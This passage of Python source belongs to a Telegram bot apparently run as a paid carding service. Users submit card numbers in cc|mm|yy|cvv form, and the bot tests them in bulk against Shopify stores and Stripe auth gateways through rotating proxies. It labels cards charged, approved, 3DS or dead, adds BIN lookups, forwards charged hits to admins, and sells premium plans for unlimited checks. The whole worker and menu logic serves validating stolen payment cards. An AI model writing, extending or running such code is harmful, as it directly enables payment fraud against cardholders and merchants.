        if not guard_admin_msg(msg): return
        parts = msg.text.strip().split(maxsplit=1)
        if len(parts) < 2:
            await msg.reply("Usage: /delau <name>"); return
        name = parts[1].strip()
        n = db_del_au_gateway(name)
        await msg.reply(panel("🗑 AU Gᴀᴛᴇᴡᴀʏ Dᴇʟᴇᴛᴇᴅ" if n else "❌ Nᴏᴛ Fᴏᴜɴᴅ",
            f"◈ Nᴀᴍᴇ ▸ <code>{name}</code>"))
    except Exception as e:
        log.warning(f"cmd_delau: {e}")

@router.message(Command("aukeys"))
@router.message(Command("augates"))
async def cmd_aukeys(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        gws = db_au_gateways(False)
        if not gws:
            await msg.reply(panel("📡 AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ Nᴏɴᴇ ᴄᴏɴꜰɪɢᴜʀᴇᴅ.")); return
        lines = []
        for g in gws:
            status = "✅" if g.get("enabled") else "❌"
            pk_full = g["pk_key"] or "(none)"
            pk_short = pk_full[:24] + "..." if len(pk_full) > 27 else pk_full
            lines.append(f"{status} <code>{g['name']}</code>\n   ▸ {pk_short}")
        await msg.reply(panel(f"📡 AU Gᴀᴛᴇᴡᴀʏꜱ ({len(gws)})", "\n".join(lines)))
    except Exception as e:
        log.warning(f"cmd_aukeys: {e}")

@router.message(Command("broadcast"))
async def cmd_broadcast(msg: Message):
    try:
        if not guard_admin_msg(msg): return
        src = msg.reply_to_message
        if not src:
            await msg.reply(panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ",
                "◈ Rᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇꜱꜱᴀɢᴇ ᴡɪᴛʜ <code>/broadcast</code>")); return
        raw = src.text or src.caption or ""
        if not raw.strip():
            await msg.reply(panel("❌ Bʀᴏᴀᴅᴄᴀꜱᴛ Fᴀɪʟᴇᴅ",
                "◈ Tʜᴇ ʀᴇᴘʟɪᴇᴅ ᴍᴇꜱꜱᴀɢᴇ ʜᴀꜱ ɴᴏ ᴛᴇxᴛ.")); return
        styled = to_styled(raw)
        body = f"<b>{styled}</b>"
        chunks = [body[i:i+4000] for i in range(0, len(body), 4000)] or [body]
        uids = db_all_uids()
        ok = fail = 0
        for target in uids:
            try:
                for chunk in chunks:
                    await bot.send_message(target, chunk)
                    await asyncio.sleep(0.03)
                ok += 1
            except Exception: fail += 1
        preview = styled[:200] + ("…" if len(styled) > 200 else "")
        await msg.reply(panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ Dᴏɴᴇ",
            f"◈ Sᴇɴᴛ    ▸ {ok}\n◈ Fᴀɪʟᴇᴅ  ▸ {fail}\n"
            f"◈ Tᴏᴛᴀʟ    ▸ {len(uids)}\n◈ Cʜᴜɴᴋꜱ  ▸ {len(chunks)}\n"
            f"{D2}\n◈ Pʀᴇᴠɪᴇᴡ ▸ {preview}"))
    except Exception as e:
        log.warning(f"cmd_broadcast: {e}")

@router.message(Command("stats"))
@router.message(Command("status"))
async def cmd_stats(msg: Message):
    try:
        db_upsert_user(msg.from_user.id, msg.from_user.username)
        tu, tp, tk, tag = db_stats()
        apis_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
        apis_park  = len(_read_lines(F_APIS)) - apis_alive
        body = (
            f"◈ Uꜱᴇʀꜱ    ▸ {tu}  (💎 {tp} ᴘʀᴇᴍɪᴜᴍ)\n"
            f"◈ Sɪᴛᴇꜱ    ▸ {len(_read_lines(F_SITES))}\n"
            f"◈ Pʀᴏxɪᴇꜱ  ▸ {len(_read_lines(F_PROXY))} ᴀʟɪᴠᴇ\n"
            f"◈ Aᴘɪꜱ     ▸ {apis_alive} ᴀʟɪᴠᴇ · {apis_park} ᴘᴀʀᴋᴇᴅ\n"
            f"◈ AU Gᴀᴛᴇꜱ ▸ {tag}\n◈ Kᴇʏꜱ     ▸ {tk}\n{D2}\n⏱ {ist_now()}"
        )
        await msg.reply(panel("📊 Bᴏᴛ Sᴛᴀᴛꜱ", body, f"🤖 {BOT_NAME}"))
    except Exception as e:
        log.warning(f"cmd_stats: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# FSM
# ══════════════════════════════════════════════════════════════════════════════
@router.message(St.awaiting_site, F.text)
async def handle_custom_site_input(msg: Message, state: FSMContext):
    try:
        uid = msg.from_user.id
        url = msg.text.strip().rstrip("/")
        if not url.startswith("http"): url = "https://" + url
        _user_cards.setdefault(uid, {})["site"] = url
        await state.clear()
        await msg.answer(panel("🌐 Pʀᴏxʏ Mᴏᴅᴇ",
            f"◈ Sɪᴛᴇ ꜱᴇᴛ ▸ <code>{url}</code>\n◈ Uꜱᴇ ᴘʀᴏxʏ?"),
            reply_markup=kb_proxy_mode())
    except Exception as e:
        log.warning(f"fsm_site: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# CALLBACKS
# ══════════════════════════════════════════════════════════════════════════════
async def _safe_edit(cb: CallbackQuery, text: str, markup=None):
    try:
        await cb.message.edit_text(text, reply_markup=markup)
    except Exception:
        try:
            await cb.message.answer(text, reply_markup=markup)
        except Exception: pass

@router.callback_query(F.data == "noop")
async def cb_noop(cb: CallbackQuery):
    try: await cb.answer()
    except Exception: pass

@router.callback_query(F.data.startswith("stop_"))
async def cb_stop(cb: CallbackQuery):
    try:
        target = int(cb.data.split("_")[1])
        uid = cb.from_user.id
        if uid != target and uid not in ADMIN_IDS:
            await cb.answer("🚫 Nᴏᴛ ʏᴏᴜʀꜱ.", show_alert=True); return
        ev = _bulk_stop.get(target)
        if ev and _bulk_active.get(target):
            ev.set()
            tasks = _running_tasks.get(target, set())
            for t in list(tasks):
                try: t.cancel()
                except Exception: pass
            await cb.answer("⛔ Sᴛᴏᴘᴘɪɴɢ…")
        else:
            await cb.answer("ɴᴏ ᴀᴄᴛɪᴠᴇ ᴄʜᴇᴄᴋ.", show_alert=True)
    except Exception as e:
        log.warning(f"cb_stop: {e}")

@router.callback_query(F.data == "menu_main")
async def cb_menu_main(cb: CallbackQuery):
    try:
        uid = cb.from_user.id; uname = cb.from_user.username or str(uid)
        db_upsert_user(uid, uname)
        body = (f"◈ Uꜱᴇʀ  ▸ @{uname}\n◈ Pʟᴀɴ  ▸ {db_plan_label(uid)}\n{D2}\n"
                f"◈ Oᴡɴᴇʀ ▸ {OWNER_TG}\n◈ Cʜᴀɴ  ▸ {OWNER_CHAN}")
        await _safe_edit(cb, panel(f"⚡ {BOT_NAME}", body, "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ"), kb_main(uid))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_menu_main: {e}")

@router.callback_query(F.data == "menu_checker")
async def cb_menu_checker(cb: CallbackQuery):
    try:
        uid = cb.from_user.id
        if not db_is_premium(uid):
            await cb.answer("🔒 Pʀᴇᴍɪᴜᴍ ʀᴇǫᴜɪʀᴇᴅ.", show_alert=True); return
        body = (f"◈ Pʟᴀɴ  ▸ {db_plan_label(uid)}\n{D2}\n"
                f"◈ /chk cc|mm|yy|cvv  → Sʜᴏᴘɪꜰʏ\n"
                f"◈ /au  cc|mm|yy|cvv  → Sᴛʀɪᴘᴇ AUᴛʜ\n"
                f"◈ /bin 123456        → Bɪɴ Lᴏᴏᴋᴜᴘ\n"
                f"◈ Bᴜʟᴋ ᴄʜᴜɴᴋ  ▸ {BULK_CHUNK}")
        await _safe_edit(cb, panel("🔍 Cʜᴇᴄᴋᴇʀ", body), kb_checker())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_menu_checker: {e}")

@router.callback_query(F.data == "menu_buy")
async def cb_menu_buy(cb: CallbackQuery):
    try:
        b = InlineKeyboardBuilder()
        b.row(btn("💎 Bᴜʏ Nᴏᴡ", url=f"https://t.me/{OWNER_TG.lstrip('@')}"))
        b.row(btn("🔙 Bᴀᴄᴋ", cb="menu_main", style="danger"))
        body = (f"◈ 7 Dᴀʏꜱ   ▸ $7\n◈ 1 Mᴏɴᴛʜ  ▸ $15\n◈ 3 Mᴏɴᴛʜꜱ ▸ $35\n{D2}\n"
                f"⭐ Uɴʟɪᴍɪᴛᴇᴅ ᴄʜᴇᴄᴋꜱ\n⭐ Sʜᴏᴘɪꜰʏ + AUᴛʜ Gᴀᴛᴇ\n⭐ Pʀɪᴏʀɪᴛʏ Sᴜᴘᴘᴏʀᴛ")
        await _safe_edit(cb, panel("💎 Pʀᴇᴍɪᴜᴍ Pʟᴀɴꜱ", body, f"Cᴏɴᴛᴀᴄᴛ {OWNER_TG}"), b.as_markup())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_menu_buy: {e}")

@router.callback_query(F.data == "menu_tools")
async def cb_menu_tools(cb: CallbackQuery):
    try:
        body = ("◈ /bin 123456  ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n"
                "◈ /mykey       ▸ Mʏ Kᴇʏꜱ\n"
                "◈ /stats       ▸ Bᴏᴛ Sᴛᴀᴛꜱ\n"
                "◈ /redeem KEY  ▸ Rᴇᴅᴇᴇᴍ ᴋᴇʏ")
        await _safe_edit(cb, panel("🛠️ Tᴏᴏʟꜱ", body), kb_back("menu_main"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_menu_tools: {e}")

@router.callback_query(F.data == "menu_stats")
async def cb_menu_stats(cb: CallbackQuery):
    try:
        tu, tp, tk, tag = db_stats()
        apis_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
        apis_park  = len(_read_lines(F_APIS)) - apis_alive
        body = (f"◈ Uꜱᴇʀꜱ   ▸ {tu} (💎 {tp})\n◈ Sɪᴛᴇꜱ   ▸ {len(_read_lines(F_SITES))}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {len(_read_lines(F_PROXY))}\n"
                f"◈ Aᴘɪꜱ    ▸ {apis_alive} ᴀʟɪᴠᴇ · {apis_park} ᴘᴀʀᴋᴇᴅ\n"
                f"◈ AU Gᴀᴛᴇ ▸ {tag}\n◈ Kᴇʏꜱ    ▸ {tk}\n{D2}\n⏱ {ist_now()}")
        await _safe_edit(cb, panel("📊 Sᴛᴀᴛꜱ", body), kb_back("menu_main"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_menu_stats: {e}")

@router.callback_query(F.data == "gate_shopify")
async def cb_gate_shopify(cb: CallbackQuery):
    try:
        uid = cb.from_user.id
        if not db_is_premium(uid):
            await cb.answer("🔒 Pʀᴇᴍɪᴜᴍ.", show_alert=True); return
        st = _user_cards.get(uid, {})
        if not st.get("cards"):
            await cb.answer("❌ Nᴏ ᴄᴀʀᴅꜱ. Sᴇɴᴅ /chk ꜰɪʀꜱᴛ.", show_alert=True); return
        st["gate"] = "shopify"
        await _safe_edit(cb, panel("🛒 Sɪᴛᴇ Mᴏᴅᴇ", "◈ Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ ꜱᴏᴜʀᴄᴇ:"), kb_site_mode())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_gate_shopify: {e}")

@router.callback_query(F.data == "site_bot")
async def cb_site_bot(cb: CallbackQuery):
    try:
        uid = cb.from_user.id
        site = _next_site()
        if not site:
            await cb.answer("❌ Nᴏ ʙᴏᴛ ꜱɪᴛᴇꜱ.", show_alert=True); return
        _user_cards.setdefault(uid, {})["site"] = site
        await _safe_edit(cb, panel("🌐 Pʀᴏxʏ Mᴏᴅᴇ",
            f"◈ Sɪᴛᴇ ▸ <code>{site.replace('https://','')}</code>\n◈ Uꜱᴇ ᴘʀᴏxʏ?"),
            kb_proxy_mode())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_site_bot: {e}")

@router.callback_query(F.data == "site_custom")
async def cb_site_custom(cb: CallbackQuery, state: FSMContext):
    try:
        await state.set_state(St.awaiting_site)
        await _safe_edit(cb, panel("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ",
            "◈ Sᴇɴᴅ ʏᴏᴜʀ Sʜᴏᴘɪꜰʏ ᴜʀʟ:"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_site_custom: {e}")

@router.callback_query(F.data == "site_mode_back")
async def cb_site_mode_back(cb: CallbackQuery):
    try:
        await _safe_edit(cb, panel("🔍 Cʜᴇᴄᴋᴇʀ", "◈ Cʜᴏᴏꜱᴇ ɢᴀᴛᴇ:"), kb_checker())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_site_mode_back: {e}")

@router.callback_query(F.data.in_({"pxy_yes", "pxy_no"}))
async def cb_proxy_choice(cb: CallbackQuery):
    try:
        uid = cb.from_user.id
        uname = cb.from_user.username or str(uid)
        st = _user_cards.get(uid, {})
        cards = st.get("cards", [])
        site  = st.get("site", "")
        gate  = st.get("gate", "shopify")
        if not cards:
            await cb.answer("❌ Sᴇꜱꜱɪᴏɴ ᴇxᴘɪʀᴇᴅ. /chk ᴀɢᴀɪɴ.", show_alert=True); return
        if _bulk_active.get(uid):
            await cb.answer("⏳ Aʟʀᴇᴀᴅʏ ʀᴜɴɴɪɴɢ. Sᴛᴏᴘ ꜰɪʀꜱᴛ.", show_alert=True); return

        proxy = ""
        if cb.data == "pxy_yes":
            px = _read_lines(F_PROXY)
            if not px:
                await cb.answer("⚠️ Nᴏ ᴘʀᴏxɪᴇꜱ ᴀᴠᴀɪʟᴀʙʟᴇ.", show_alert=True)
            else:
                proxy = random.choice(px)

        await _safe_edit(cb, panel("⏳ Sᴛᴀʀᴛɪɴɢ…",
            f"◈ Cᴀʀᴅꜱ ▸ {len(cards)}\n◈ Pʀᴏxʏ ▸ {'✅' if proxy else '🚫'}"), kb_stop(uid))
        await cb.answer()

        if gate == "shopify":
            try:
                alive, parked = await _health_all_apis()
                if alive == 0:
                    await _safe_edit(cb, panel("❌ Nᴏ Lɪᴠᴇ APIs",
                        f"◈ Aʟʟ {parked} APIs ᴘᴀʀᴋᴇᴅ.\n◈ Uꜱᴇ /apihealth ᴛᴏ ʀᴇ-ᴘʀᴏʙᴇ."),
                        kb_back("menu_checker"))
                    return
            except Exception:
                pass

        asyncio.create_task(
            _worker(cb.message.chat.id, cb.message.message_id, uid, uname,
                    cards, gate, site, proxy)
        )
    except Exception as e:
        log.warning(f"cb_proxy_choice: {e}")

# admin callbacks — same hardening
@router.callback_query(F.data == "adm_panel")
async def cb_adm_panel(cb: CallbackQuery):
    try:
        uid = cb.from_user.id
        if uid not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        tu, tp, tk, tag = db_stats()
        apis_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
        apis_park  = len(_read_lines(F_APIS)) - apis_alive
        body = (f"◈ Uꜱᴇʀꜱ ▸ {tu}  ◈ Sɪᴛᴇꜱ ▸ {len(_read_lines(F_SITES))}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {len(_read_lines(F_PROXY))}  ◈ Aᴘɪꜱ ▸ {apis_alive} ᴀʟɪᴠᴇ · {apis_park} ᴘᴀʀᴋᴇᴅ\n"
                f"◈ AU Gᴀᴛᴇꜱ ▸ {tag}")
        await _safe_edit(cb, panel("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", body), kb_admin())
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_panel: {e}")

@router.callback_query(F.data == "adm_users")
async def cb_adm_users(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        rows = db_all_users()
        lines = []; now = int(time.time())
        for r in rows:
            exp = ""
            if r["expires"]:
                rem = r["expires"] - now
                exp = f" ({rem//86400}d)" if rem > 0 else " (exp)"
            lines.append(f"◈ <code>{r['uid']}</code> @{r['username'] or '?'} [{r['plan']}{exp}]")
        await _safe_edit(cb, panel(f"👥 Uꜱᴇʀꜱ ({len(rows)})", "\n".join(lines) or "none"), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_users: {e}")

@router.callback_query(F.data == "adm_keys")
async def cb_adm_keys(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        rows = db_recent_keys(30)
        lines = []
        for r in rows:
            with dbc() as c:
                used = c.execute("SELECT COUNT(*) FROM key_redeems WHERE key=?", (r["key"],)).fetchone()[0]
            lines.append(f"◈ <code>{r['key']}</code> {r['plan']} {r['days']}d [{used}/{r['max_users']}]")
        await _safe_edit(cb, panel(f"🔑 Kᴇʏꜱ ({len(rows)})", "\n".join(lines) or "none"), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_keys: {e}")

@router.callback_query(F.data == "adm_proxies")
async def cb_adm_proxies(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        px = _read_lines(F_PROXY)
        lines = [f"◈ <code>{p}</code>" for p in px[:20]]
        if len(px) > 20: lines.append(f"◈ …ᴀɴᴅ {len(px)-20} ᴍᴏʀᴇ")
        await _safe_edit(cb, panel(f"🌐 Pʀᴏxɪᴇꜱ ({len(px)} ᴀʟɪᴠᴇ)", "\n".join(lines) or "◈ Nᴏɴᴇ"), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_proxies: {e}")

@router.callback_query(F.data == "adm_sites")
async def cb_adm_sites(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        sites = _read_lines(F_SITES)
        lines = [f"◈ <code>{s.replace('https://','')}</code>" for s in sites[:20]]
        if len(sites) > 20: lines.append(f"◈ …ᴀɴᴅ {len(sites)-20} ᴍᴏʀᴇ")
        await _safe_edit(cb, panel(f"🔗 Sɪᴛᴇꜱ ({len(sites)})", "\n".join(lines) or "◈ Nᴏɴᴇ"), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_sites: {e}")

@router.callback_query(F.data == "adm_apis")
async def cb_adm_apis(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        urls = _read_lines(F_APIS)
        alive = [u for u in urls if _api_alive.get(u, True)]
        parked = [u for u in urls if not _api_alive.get(u, True)]
        lines = []
        for u in alive[:10]:
            lines.append(f"✅ <code>{u.replace('https://','')}</code>")
        if len(alive) > 10: lines.append(f"◈ …+{len(alive)-10} ᴀʟɪᴠᴇ")
        if parked:
            lines.append(D2)
            for u in parked[:6]:
                lines.append(f"❌ <code>{u.replace('https://','')}</code> (fails {_api_fails.get(u,0)})")
            if len(parked) > 6: lines.append(f"◈ …+{len(parked)-6} ᴘᴀʀᴋᴇᴅ")
        body = "\n".join(lines) or "◈ Nᴏɴᴇ"
        body += f"\n{D2}\n◈ /apihealth · /delapi parked"
        await _safe_edit(cb, panel(f"📡 Aᴘɪꜱ ({len(alive)} ᴀʟɪᴠᴇ · {len(parked)} ᴘᴀʀᴋᴇᴅ)", body), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_apis: {e}")

@router.callback_query(F.data == "adm_au")
async def cb_adm_au(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        gws = db_au_gateways(False)
        if not gws:
            body = "◈ Nᴏɴᴇ\n\n◈ /addau ᴛᴏ ᴀᴅᴅ"
        else:
            lines = []
            for g in gws[:10]:
                pk_full = g["pk_key"] or "(none)"
                pk_short = pk_full[:20] + "..." if len(pk_full) > 23 else pk_full
                st = "✅" if g.get("enabled") else "❌"
                lines.append(f"{st} <code>{g['name']}</code>\n   ▸ {pk_short}")
            body = "\n".join(lines)
            if len(gws) > 10: body += f"\n\n◈ +{len(gws)-10} ᴍᴏʀᴇ"
            body += "\n\n◈ /addau · /delau · /aukeys"
        await _safe_edit(cb, panel(f"🔐 AU Gᴀᴛᴇᴡᴀʏꜱ ({len(gws)})", body), kb_back("adm_panel"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_au: {e}")

@router.callback_query(F.data == "adm_bc")
async def cb_adm_bc(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        await _safe_edit(cb, panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ",
            "◈ Rᴇᴘʟʏ ᴛᴏ ᴀɴʏ ᴍᴇꜱꜱᴀɢᴇ ᴡɪᴛʜ <code>/broadcast</code>"))
        await cb.answer()
    except Exception as e:
        log.warning(f"cb_adm_bc: {e}")

@router.callback_query(F.data == "adm_health")
async def cb_adm_health(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        await cb.answer("🩺 Pʀᴏʙɪɴɢ…")
        asyncio.create_task(_health_all_apis(notify_cid=cb.message.chat.id))
    except Exception as e:
        log.warning(f"cb_adm_health: {e}")

@router.callback_query(F.data == "adm_sweep")
async def cb_adm_sweep(cb: CallbackQuery):
    try:
        if cb.from_user.id not in ADMIN_IDS: await cb.answer("🚫", show_alert=True); return
        await cb.answer("🔄 Sᴡᴇᴇᴘɪɴɢ…")
        asyncio.create_task(_sweep_proxies(notify_cid=cb.message.chat.id))
    except Exception as e:
        log.warning(f"cb_adm_sweep: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# WORKER (with 3x retry on error cards)
# ══════════════════════════════════════════════════════════════════════════════
async def _check_one_card(card, gate, site, proxy, au_gws, stop_ev):
    """Single attempt — returns (kind, resp, card_site, res)."""
    if gate == "au":
        res = await asyncio.to_thread(check_stripe_auth_sync, card, au_gws, proxy, stop_ev)
        kind = classify_au(res)
        return kind, res.get("Response","?"), res.get("Gateway","Stripe Auth"), res
    else:
        card_site = _next_site() or site
        res = await call_shopify(card, card_site, proxy, stop=stop_ev)
        kind = classify(res)
        return kind, res.get("Response","?"), card_site, res

async def _worker(cid, mid, uid, uname, cards, gate, site, proxy):
    total = len(cards)
    _bulk_active[uid] = True
    _bulk_stop[uid]   = threading.Event()
    stop_ev           = _bulk_stop[uid]
    db_session_init(uid, cid, mid)
    db_add_usage(uid, total > 1, total)

    au_gws = db_au_gateways() if gate == "au" else []
    if gate == "au" and not au_gws:
        try: await bot.edit_message_text(panel("❌ Nᴏ AU Gᴀᴛᴇᴡᴀʏꜱ", "◈ /addau ꜰɪʀꜱᴛ"),
                                          chat_id=cid, message_id=mid)
        except Exception: pass
        _bulk_active[uid] = False
        return

    if gate == "shopify" and not any(_api_alive.get(u, True) for u in _read_lines(F_APIS)):
        try:
            await bot.edit_message_text(panel("❌ Nᴏ Lɪᴠᴇ APIs", "◈ Uꜱᴇ /apihealth ᴛᴏ ʀᴇ-ᴘʀᴏʙᴇ."),
                                        chat_id=cid, message_id=mid, reply_markup=kb_back("menu_checker"))
        except Exception: pass
        _bulk_active[uid] = False
        return

    charged_r, approved_r, threeds_r, dead_r, error_r = [], [], [], [], []
    last_cc = last_resp = "—"
    last_site = site or (au_gws[0]["ajax_url"] if au_gws else "—")
    last_price = None
    last_currency = ""
    dashboard_gate = "AUTH" if gate == "au" else "SHOPIFY"
    sem = asyncio.Semaphore(MAX_THREADS)

    async def _edit(text, markup=None):
        try:
            await bot.edit_message_text(text, chat_id=cid, message_id=mid, reply_markup=markup)
        except Exception: pass

    task_set = set()
    _running_tasks[uid] = task_set

    async def _one(card, idx):
        nonlocal last_cc, last_resp, last_site, last_price, last_currency
        if stop_ev.is_set(): return
        try:
            kind = "error"
            resp = "?"
            card_site = site or "—"
            res = {}
            # retry on error up to ERROR_RETRY_COUNT times
            for attempt in range(ERROR_RETRY_COUNT):
                if stop_ev.is_set(): return
                async with sem:
                    if stop_ev.is_set(): return
                    try:
                        kind, resp, card_site, res = await _check_one_card(
                            card, gate, site, proxy, au_gws, stop_ev)
                    except Exception as e:
                        log.warning(f"check_one crash: {e}")
                        kind, resp, card_site, res = "error", "NET_ERROR", site, {}
                if kind != "error":
                    break
                if attempt < ERROR_RETRY_COUNT - 1:
                    await asyncio.sleep(ERROR_RETRY_DELAY)

            if stop_ev.is_set(): return

            num = card.split("|")[0]
            bin_info = ""
            if kind in ("charged", "approved", "threeds"):
                try: bin_info = await _lookup_bin(num[:6])
                except Exception: bin_info = ""

            last_cc = card; last_resp = resp; last_site = card_site
            price_val = res.get("Price") if gate == "shopify" else None
            curr_val  = res.get("Currency", "") if gate == "shopify" else ""
            last_price = price_val
            last_currency = curr_val

            price_tag = _fmt_price(price_val, curr_val)
            entry_tail = f"{price_tag} | {bin_info}" if price_tag else bin_info

            if kind == "charged":
                db_session_tick(uid, "charged")
                charged_r.append(f"{card} | {card_site} | {resp} | {entry_tail}")
            elif kind == "approved":
                db_session_tick(uid, "approved")
                approved_r.append(f"{card} | {card_site} | {resp} | {entry_tail}")
            elif kind == "threeds":
                db_session_tick(uid, "threeds")
                threeds_r.append(f"{card} | {card_site} | {resp}")
            elif kind == "error":
                db_session_tick(uid, "errors")
                error_r.append(f"{card} | {resp} (after {ERROR_RETRY_COUNT} retries)")
            else:
                db_session_tick(uid, "dead")
                dead_r.append(f"{card} | {resp}")

            s = db_session_get(uid)
            if s and (idx % 5 == 0 or kind in ("charged", "approved", "threeds")):
                await _edit(build_dashboard(uname, uid, total, idx+1, s,
                                           last_cc, last_resp, last_site,
                                           gate=dashboard_gate,
                                           last_price=last_price,
                                           last_currency=last_currency), kb_stop(uid))

            if kind in ("charged", "approved"):
                hit = build_hit(uname, uid, card, res, kind, bin_info,
                                gate="Stripe Auth" if gate == "au" else "Shopify")
                try: await bot.send_message(cid, hit)
                except Exception: pass
                if kind == "charged" and gate == "shopify":
                    for aid in ADMIN_IDS:
                        if aid != uid:
                            try: await bot.send_message(aid, hit)
                            except Exception: pass
        except asyncio.CancelledError:
            return
        except Exception as e:
            log.warning(f"worker task err: {e}")

    tasks = []
    for i, c in enumerate(cards):
        if stop_ev.is_set(): break
        t = asyncio.create_task(_one(c, i))
        task_set.add(t)
        tasks.append(t)

    try:
        await asyncio.gather(*tasks, return_exceptions=True)
    except asyncio.CancelledError:
        for t in tasks:
            try: t.cancel()
            except Exception: pass

    stopped = stop_ev.is_set()
    _bulk_active[uid] = False
    db_session_close(uid)
    _running_tasks.pop(uid, None)

    s = db_session_get(uid)
    checked = s["checked"] if s else 0
    if s:
        await _edit(build_dashboard(uname, uid, total, checked, s,
                                    last_cc, last_resp, last_site,
                                    gate=dashboard_gate,
                                    last_price=last_price,
                                    last_currency=last_currency), kb_done())

    if checked > 1:
        txt = build_results_file(
            uname, uid, total, s["start_ts"] if s else int(time.time()),
            charged_r, approved_r, threeds_r, dead_r, error_r,
            gate="Stripe Auth" if gate == "au" else "Shopify")
        if stopped:
            txt = f"--- STOPPED BY USER ({checked}/{total} checked) ---\n\n" + txt
        fname = f"results_{gate}_{datetime.now(IST).strftime('%Y%m%d_%H%M%S')}.txt"
        try:
            await bot.send_document(cid, BufferedInputFile(txt.encode(), filename=fname),
                                    caption=panel("📄 Rᴇꜱᴜʟᴛꜱ",
                                        f"◈ Tᴏᴛᴀʟ    ▸ {total}\n"
                                        f"◈ Cʜᴇᴄᴋᴇᴅ  ▸ {checked}\n"
                                        f"◈ Cʜᴀʀɢᴇᴅ  ▸ {len(charged_r)}\n"
                                        f"◈ Aᴘᴘʀᴏᴠᴇᴅ ▸ {len(approved_r)}\n"
                                        f"◈ 3Dꜱ       ▸ {len(threeds_r)}\n"
                                        f"◈ Dᴇᴀᴅ      ▸ {len(dead_r)}\n"
                                        f"◈ Eʀʀᴏʀꜱ   ▸ {len(error_r)}"))
        except Exception as e: log.warning(f"results send: {e}")

    _bulk_stop.pop(uid, None)

# ══════════════════════════════════════════════════════════════════════════════
# SWEEP + HEALTH LOOPS
# ══════════════════════════════════════════════════════════════════════════════
async def _sweep_proxies(notify_cid: int = 0):
    try:
        all_px = _read_lines(F_PROXY)
        if not all_px:
            if notify_cid:
                try: await bot.send_message(notify_cid, panel("⚠️ Sᴡᴇᴇᴘ", "◈ Nᴏ ᴘʀᴏxɪᴇꜱ ꜰᴏᴜɴᴅ."))
                except Exception: pass
            return
        sem = asyncio.Semaphore(15)
        async def _one(p):
            async with sem:
                try: return p, await _probe_proxy(p)
                except Exception: return p, False
        results = await asyncio.gather(*[_one(p) for p in all_px], return_exceptions=True)
        alive_list = []
        dead = 0
        for r in results:
            if isinstance(r, tuple):
                p, ok = r
                if ok: alive_list.append(p)
                else: dead += 1
        async with _file_locks[F_PROXY]:
            _write_lines(F_PROXY, alive_list)
        msg = panel("🔄 Pʀᴏxʏ Sᴡᴇᴇᴘ Dᴏɴᴇ",
                    f"◈ Aʟɪᴠᴇ   ▸ {len(alive_list)}\n◈ Dᴇᴀᴅ    ▸ {dead}\n"
                    f"◈ Pᴀꜱꜱᴇꜱ  ▸ {PROXY_PROBE_PASSES}\n⏱ {ist_now()}")
        if notify_cid:
            try: await bot.send_message(notify_cid, msg)
            except Exception: pass
        else:
            for aid in ADMIN_IDS:
                try: await bot.send_message(aid, msg)
                except Exception: pass
    except Exception as e:
        log.warning(f"sweep crash: {e}")

async def _sweep_loop():
    while True:
        await asyncio.sleep(PROXY_SWEEP_SECS)
        try: await _sweep_proxies()
        except Exception as e: log.warning(f"sweep err: {e}")

async def _health_loop():
    while True:
        await asyncio.sleep(API_HEALTH_SECS)
        try: await _health_all_apis()
        except Exception as e: log.warning(f"health err: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# GLOBAL ERROR HANDLER — never kills polling
# ══════════════════════════════════════════════════════════════════════════════
@dp.errors()
async def _on_error(event):
    try:
        log.warning(f"handler error: {event.exception}")
    except Exception: pass
    return True

# ══════════════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════════════
async def main():
